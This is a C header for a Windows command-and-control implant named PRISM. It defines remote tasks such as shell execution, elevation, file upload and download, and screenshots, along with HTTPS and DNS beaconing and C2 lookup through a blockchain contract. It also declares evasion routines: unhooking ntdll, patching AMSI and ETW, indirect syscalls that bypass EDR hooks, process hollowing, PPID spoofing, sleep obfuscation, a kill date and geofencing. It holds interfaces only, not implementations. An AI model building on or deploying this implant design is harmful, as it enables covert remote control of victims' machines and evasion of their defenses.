#ifndef PRISM_H
#define PRISM_H

#include <windows.h>
#include <winhttp.h>
#include <wincrypt.h>
#include <bcrypt.h>

#pragma comment(lib, "winhttp.lib")
#pragma comment(lib, "bcrypt.lib")
#pragma comment(lib, "crypt32.lib")

#define PRISM_VERSION          0x0001
#define MAX_MODULE_NAME        64
#define MAX_MODULE_DESC        256
#define AES_KEY_SIZE           32
#define AES_IV_SIZE            12
#define AES_TAG_SIZE           16
#define AGENT_ID_SIZE          16
#define MAX_TASK_DATA          (1024 * 1024 * 4)
#define DEFAULT_SLEEP_MS       5000
#define DEFAULT_JITTER_PCT     20
#define DNS_MAX_LABEL          63
#define DNS_MAX_TXT            255

// TLS cert pin (review #1, #23). Defined in main.c from CFG_CERT_PIN.
extern const BYTE g_cert_pin[32];
extern const BYTE g_cert_pin_set;   // 0 or 1
extern const BYTE g_insecure_tls_ok; // 0 or 1

typedef enum {
    TRANSPORT_HTTPS = 0,
    TRANSPORT_DNS   = 1,
} TRANSPORT_TYPE;

typedef enum {
    TASK_NOP          = 0x00,
    TASK_SHELL        = 0x01,
    TASK_LOAD_MODULE  = 0x02,
    TASK_RUN_MODULE   = 0x03,
    TASK_UNLOAD_MODULE= 0x04,
    TASK_SET_SLEEP    = 0x05,
    TASK_SET_JITTER   = 0x06,
    TASK_EXIT         = 0x07,
    TASK_SYSINFO      = 0x08,
    TASK_SWITCH_TRANSPORT = 0x09,
    TASK_ELEVATE      = 0x0A,
    TASK_UPLOAD       = 0x0B,
    TASK_DOWNLOAD     = 0x0C,
    TASK_SCREENSHOT   = 0x0D,
    TASK_FILE_LIST    = 0x0E,
    TASK_PWD          = 0x0F,
    TASK_CD           = 0x10,
    TASK_DEPLOY       = 0x11,
} TASK_TYPE;

typedef enum {
    TRANSFORM_NONE   = 0,
    TRANSFORM_BASE64 = 1,
} BODY_TRANSFORM;

#define MAX_URI_POOL   8
#define MAX_UA_POOL    4

typedef struct {
    WCHAR    get_verb[8];
    WCHAR    post_verb[8];
    LPCWSTR  uri_checkin[MAX_URI_POOL];
    LPCWSTR  uri_task[MAX_URI_POOL];
    LPCWSTR  uri_result[MAX_URI_POOL];
    LPCWSTR  uri_module[MAX_URI_POOL];
    WCHAR    headers[1024];
    LPCWSTR  user_agents[MAX_UA_POOL];
    BODY_TRANSFORM body_transform;
    char     body_prepend[128];
    char     body_append[128];
    BOOL     use_cookie_data;
    char     cookie_name[64];
} C2_PROFILE;

typedef enum {
    RESULT_SUCCESS    = 0x00,
    RESULT_ERROR      = 0x01,
    RESULT_PENDING    = 0x02,
} RESULT_STATUS;

#pragma pack(push, 1)

typedef struct {
    BYTE   agent_id[AGENT_ID_SIZE];
    DWORD  task_id;
    DWORD  task_type;
    DWORD  data_len;
    // followed by data_len bytes
} TASK_HEADER;

typedef struct {
    BYTE   agent_id[AGENT_ID_SIZE];
    DWORD  task_id;
    DWORD  status;
    DWORD  data_len;
    // followed by data_len bytes
} RESULT_HEADER;

typedef struct {
    BYTE   agent_id[AGENT_ID_SIZE];
    DWORD  os_major;
    DWORD  os_minor;
    DWORD  os_build;
    DWORD  arch;          // 0 = x86, 1 = x64
    DWORD  integrity;     // token integrity level
    DWORD  pid;
    WCHAR  hostname[MAX_COMPUTERNAME_LENGTH + 1];
    WCHAR  username[256];
    WCHAR  domain[256];
    // Proof-of-hollow (offset 1096). The implant reports its actual
    // process image name (via QueryFullProcessImageNameW), parent PID
    // (via NtQueryInformationProcess), and a hollowed flag set when the
    // image basename does not match the original implant EXE name. The
    // teamserver surfaces these so the operator can confirm execution
    // from inside the hollowed target at a glance.
    WCHAR  image_name[MAX_PATH];
    DWORD  parent_pid;
    DWORD  hollowed;
} CHECKIN_DATA;

#pragma pack(pop)

// EVM-resolved C2 config (plaintext before AES-256-GCM encryption)
#define EVM_CONFIG_MAGIC       0x4D535250  // "PRSM" little-endian
#define EVM_CONFIG_VERSION     2
#define EVM_HOST_FIELD_LEN     64

#pragma pack(push, 1)
typedef struct {
    DWORD magic;                         // EVM_CONFIG_MAGIC for validation
    WORD  version;                       // config format version
    WORD  flags;                         // bit 0: has DNS domain
    WORD  https_port;
    WORD  dns_port;
    char  https_host[EVM_HOST_FIELD_LEN]; // C2 domain, null-terminated
    char  dns_domain[EVM_HOST_FIELD_LEN]; // DNS domain, null-terminated
    DWORD chain_id;                      // EVM chain id (review #12); 0 = skip check
} EVM_C2_CONFIG;                         // 144 bytes total
#pragma pack(pop)

typedef struct {
    BYTE   key[AES_KEY_SIZE];
    BYTE   agent_id[AGENT_ID_SIZE];
    DWORD  sleep_ms;
    DWORD  jitter_pct;
    TRANSPORT_TYPE active_transport;

    // HTTPS config
    WCHAR  https_host[256];
    DWORD  https_port;
    WCHAR  https_checkin_uri[256];
    WCHAR  https_task_uri[256];
    WCHAR  https_result_uri[256];
    WCHAR  https_module_uri[256];
    WCHAR  user_agent[256];

    // DNS config
    char   dns_domain[256];
    char   dns_resolver[64];

    BOOL   running;

    // Kill date (UTC epoch) — implant self-destructs after this time
    ULONG64 kill_date;

    // Geofencing — only execute if locale/timezone matches
    char    geo_locale[16];    // e.g. "en-US", "" = disabled
    char    geo_timezone[64];  // e.g. "Eastern Standard Time", "" = disabled
    WCHAR   geo_domain[256];   // required AD domain, L"" = disabled

    // PPID spoof target for child processes
    char    spoof_parent[64];  // e.g. "explorer.exe"

    // Sleep obfuscation
    BOOL    sleep_obf_enabled;

    // EVM blockchain-based C2 resolution (optional — empty contract = disabled)
    char    evm_contract[64];     // "0x..." hex contract address, "" = disabled
    WCHAR   evm_rpc_host[256];    // JSON-RPC endpoint host
    DWORD   evm_rpc_port;
    DWORD   evm_chain_id;         // EVM chain id; 0 = skip the check (review #12)

    // Optional pinned server-certificate SHA-256 fingerprint. When non-zero
    // (first byte != 0), the HTTPS transport retrieves the server cert and
    // validates its SHA-256 against this pin instead of disabling TLS
    // validation entirely. Empty (all-zero) keeps legacy "ignore all" behaviour
    // but is strongly discouraged for operational use.
    BYTE    cert_pin_sha256[32];

    // Malleable profile
    C2_PROFILE* profile;
} PRISM_CONFIG;

// Cap the stack usage of task handlers — never allocate request-sized buffers
// on the stack. The default Windows thread stack is 1 MB; MAX_TASK_DATA is 4 MB.
#define TASK_STACK_BUF  4096

// -- comms/transport.h --
typedef struct _TRANSPORT TRANSPORT;
struct _TRANSPORT {
    TRANSPORT_TYPE type;
    BOOL (*init)(TRANSPORT* t, PRISM_CONFIG* cfg);
    BOOL (*checkin)(TRANSPORT* t, CHECKIN_DATA* data);
    BOOL (*get_tasks)(TRANSPORT* t, PBYTE* out, DWORD* out_len);
    BOOL (*send_result)(TRANSPORT* t, RESULT_HEADER* hdr, PBYTE data);
    BOOL (*fetch_module)(TRANSPORT* t, const char* name, PBYTE* out, DWORD* out_len);
    void (*cleanup)(TRANSPORT* t);
    void* ctx;
};

// -- loader/loader.h --
typedef struct {
    DWORD   version;
    char    name[MAX_MODULE_NAME];
    char    description[MAX_MODULE_DESC];
} MODULE_INFO;

typedef DWORD(WINAPI *PFN_MODULE_ENTRY)(PBYTE args, DWORD args_len, PBYTE* output, DWORD* output_len);
typedef void (WINAPI *PFN_MODULE_CLEANUP)(PBYTE output);
typedef MODULE_INFO* (WINAPI *PFN_MODULE_GETINFO)(void);

typedef struct _LOADED_MODULE {
    char              name[MAX_MODULE_NAME];
    LPVOID            base;
    DWORD             size;
    LONG              refcount;   // reference count — freed when it hits 0
    BOOL              removing;   // marked for removal; reject new acquires
    PFN_MODULE_ENTRY  entry;
    PFN_MODULE_CLEANUP cleanup;
    PFN_MODULE_GETINFO getinfo;
    struct _LOADED_MODULE* next;
} LOADED_MODULE;

// -- core function prototypes --
BOOL   prism_init(PRISM_CONFIG* cfg);
void   prism_run(PRISM_CONFIG* cfg);
void   prism_shutdown(PRISM_CONFIG* cfg);

typedef void (*ELEVATED_OP)(void* ctx);

void   prism_set_elevated_token(HANDLE tok, DWORD pid);
HANDLE prism_get_elevated_token(void);
DWORD  prism_get_elevated_pid(void);
void   prism_clear_elevated_token(void);
BOOL   prism_with_elevated_token(ELEVATED_OP op, void* ctx);
BOOL   prism_run_elevated_threaded(ELEVATED_OP op, void* ctx, DWORD timeout_ms);

// transport
BOOL   transport_https_create(TRANSPORT* t);
BOOL   transport_dns_create(TRANSPORT* t);

// loader
LOADED_MODULE* loader_reflective_load(PBYTE dll_data, DWORD dll_size);
BOOL           loader_call_module(LOADED_MODULE* mod, PBYTE args, DWORD args_len, PBYTE* out, DWORD* out_len);
void           loader_free_module(LOADED_MODULE* mod);
LOADED_MODULE* loader_find(const char* name);
void           loader_acquire(LOADED_MODULE* mod);
void           loader_release(LOADED_MODULE* mod);
void           loader_add(LOADED_MODULE* mod);
void           loader_remove(const char* name);

// Statically-linked builtin modules. The builder regenerates
// src/loader/prism_builtin_modules.c whenever --core-modules is passed; the
// baseline version in the repo registers nothing so manual builds still link.
// Safe to call multiple times — idempotent on the module list.
void           loader_load_static_all(void);

// crypto
BOOL   crypto_aes_encrypt(PBYTE key, PBYTE plaintext, DWORD pt_len, PBYTE* ciphertext, DWORD* ct_len);
BOOL   crypto_aes_decrypt(PBYTE key, PBYTE ciphertext, DWORD ct_len, PBYTE* plaintext, DWORD* pt_len);
BOOL   crypto_rand_bytes(PBYTE buf, DWORD len);

// buffer (review #10) — shared heap grow with DWORD-wrap guard.
BOOL   buf_grow(DWORD* capacity, PBYTE* buf, DWORD needed);

// EVM blockchain resolution
BOOL   evm_resolve(PRISM_CONFIG* cfg);

// evasion
BOOL   evasion_unhook_ntdll(void);
BOOL   evasion_patch_amsi(void);
BOOL   evasion_patch_etw(void);

// runpe
BOOL   runpe_hollow(PBYTE payload_pe, DWORD payload_size, const char* target_name, DWORD* out_pid);

// sleep obfuscation
BOOL   sleep_obf_init(void);
void   sleep_obf_sleep(DWORD ms);

// indirect syscalls
BOOL   syscalls_init(void);
DWORD  syscall_get_ssn(const char* name);
PVOID  syscall_get_addr(const char* name);

// Cross-process memory R/W via indirect syscalls. Bypass the
// kernel32 ReadProcessMemory / WriteProcessMemory stubs (common EDR
// hook targets) and call NtReadVirtualMemory / NtWriteVirtualMemory
// directly via the syscall gadget resolved in syscalls_init. Requires
// syscalls_init() to have run; falls back to the kernel32 stub otherwise.
NTSTATUS syscall_read_virtual_memory (HANDLE hProc, PVOID baseAddr, PVOID buf, SIZE_T size, PSIZE_T bytesRead);
NTSTATUS syscall_write_virtual_memory(HANDLE hProc, PVOID baseAddr, LPCVOID buf, SIZE_T size, PSIZE_T bytesWritten);

// ppid spoofing
BOOL   spoof_create_process(const char* cmdline, const char* parent_name,
                            DWORD creation_flags, PROCESS_INFORMATION* pi);

// malleable profiles
extern C2_PROFILE g_default_profile;
LPCWSTR profile_pick_uri(LPCWSTR* pool);
LPCWSTR profile_pick_ua(C2_PROFILE* p);
BOOL    profile_transform_send(C2_PROFILE* p, PBYTE data, DWORD data_len, PBYTE* out, DWORD* out_len);
BOOL    profile_transform_recv(C2_PROFILE* p, PBYTE data, DWORD data_len, PBYTE* out, DWORD* out_len);

// PEB-based module resolution (replaces GetModuleHandleA/LoadLibraryA/GetProcAddress)
BOOL    resolve_init(void);
HMODULE resolve_get_module(const char* name);
HMODULE resolve_load_module(const char* name);
PVOID   resolve_get_proc(HMODULE hMod, const char* name);
HMODULE resolve_ntdll(void);

// task processing
void   task_process(PRISM_CONFIG* cfg, TRANSPORT* t, TASK_HEADER* task, PBYTE data);

#endif // PRISM_H
